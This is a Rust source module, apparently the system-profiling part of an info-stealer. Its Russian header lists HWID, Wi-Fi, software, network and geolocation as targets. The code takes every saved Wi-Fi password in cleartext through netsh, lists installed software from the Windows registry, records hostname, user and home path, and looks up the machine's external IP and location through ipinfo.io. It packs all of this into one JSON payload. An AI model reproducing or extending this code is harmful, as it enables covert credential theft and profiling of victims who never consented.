// rust | src/system.rs | runtime: Win/macOS/Android | цель: HWID, Wi-Fi, софт, сеть, геолокация
use std::process::Command;
use serde_json::{json, Value};

pub fn hwid() -> String {
    let host = hostname::get()
        .map(|h| h.to_string_lossy().to_string())
        .unwrap_or_else(|_| "unknown".into());
    let user = std::env::var("USER")
        .or_else(|_| std::env::var("USERNAME"))
        .unwrap_or_else(|_| "unknown".into());
    format!("{}|{}", host, user)
}

pub fn os_info() -> Value {
    json!({
        "os": std::env::consts::OS,
        "arch": std::env::consts::ARCH,
        "hostname": hostname::get().map(|h| h.to_string_lossy().to_string()).unwrap_or_default(),
        "user": std::env::var("USER").or_else(|_| std::env::var("USERNAME")).unwrap_or_default(),
        "home": dirs::home_dir().map(|p| p.to_string_lossy().to_string()).unwrap_or_default(),
    })
}

/// Wi-Fi пароли (Windows: netsh wlan).
#[cfg(windows)]
pub fn wifi_passwords() -> Vec<Value> {
    let mut out = Vec::new();
    if let Ok(profiles_out) = Command::new("netsh")
        .args(["wlan", "show", "profiles"])
        .output()
    {
        let text = String::from_utf8_lossy(&profiles_out.stdout);
        for line in text.lines() {
            if let Some(idx) = line.find(':') {
                let name = line[idx + 1..].trim().to_string();
                if name.is_empty() { continue; }
                if let Ok(pass_out) = Command::new("netsh")
                    .args(["wlan", "show", "profile", &name, "key=clear"])
                    .output()
                {
                    let pass_text = String::from_utf8_lossy(&pass_out.stdout);
                    for l in pass_text.lines() {
                        if l.contains("Key Content") {
                            if let Some(pidx) = l.find(':') {
                                let pass = l[pidx + 1..].trim().to_string();
                                out.push(json!({"ssid": name, "pass": pass}));
                            }
                        }
                    }
                }
            }
        }
    }
    out
}

#[cfg(not(windows))]
pub fn wifi_passwords() -> Vec<Value> {
    Vec::new()
}

/// Список установленного софта (Windows: реестр).
#[cfg(windows)]
pub fn installed_software() -> Vec<String> {
    use winreg::enums::*;
    use winreg::RegKey;
    let mut out = Vec::new();
    let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);
    let paths = [
        "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall",
        "SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Uninstall",
    ];
    for p in paths.iter() {
        if let Ok(key) = hklm.open_subkey(p) {
            for name in key.enum_keys().flatten() {
                if let Ok(sub) = key.open_subkey(&name) {
                    let disp: String = sub.get_value("DisplayName").unwrap_or_default();
                    if !disp.is_empty() {
                        out.push(disp);
                    }
                }
            }
        }
    }
    out
}

#[cfg(not(windows))]
pub fn installed_software() -> Vec<String> {
    Vec::new()
}

/// Внешний IP + геолокация (через ipinfo.io, без ключа — базовые данные).
pub fn geo_ip() -> Value {
    let client = reqwest::blocking::Client::builder()
        .timeout(std::time::Duration::from_secs(5))
        .build();
    if let Ok(c) = client {
        if let Ok(resp) = c.get("https://ipinfo.io/json").send() {
            if let Ok(j) = resp.json::<Value>() {
                return j;
            }
        }
    }
    json!({})
}

pub fn gather_system() -> Value {
    json!({
        "hwid": hwid(),
        "os": os_info(),
        "wifi": wifi_passwords(),
        "software": installed_software(),
        "geo": geo_ip()
    })
}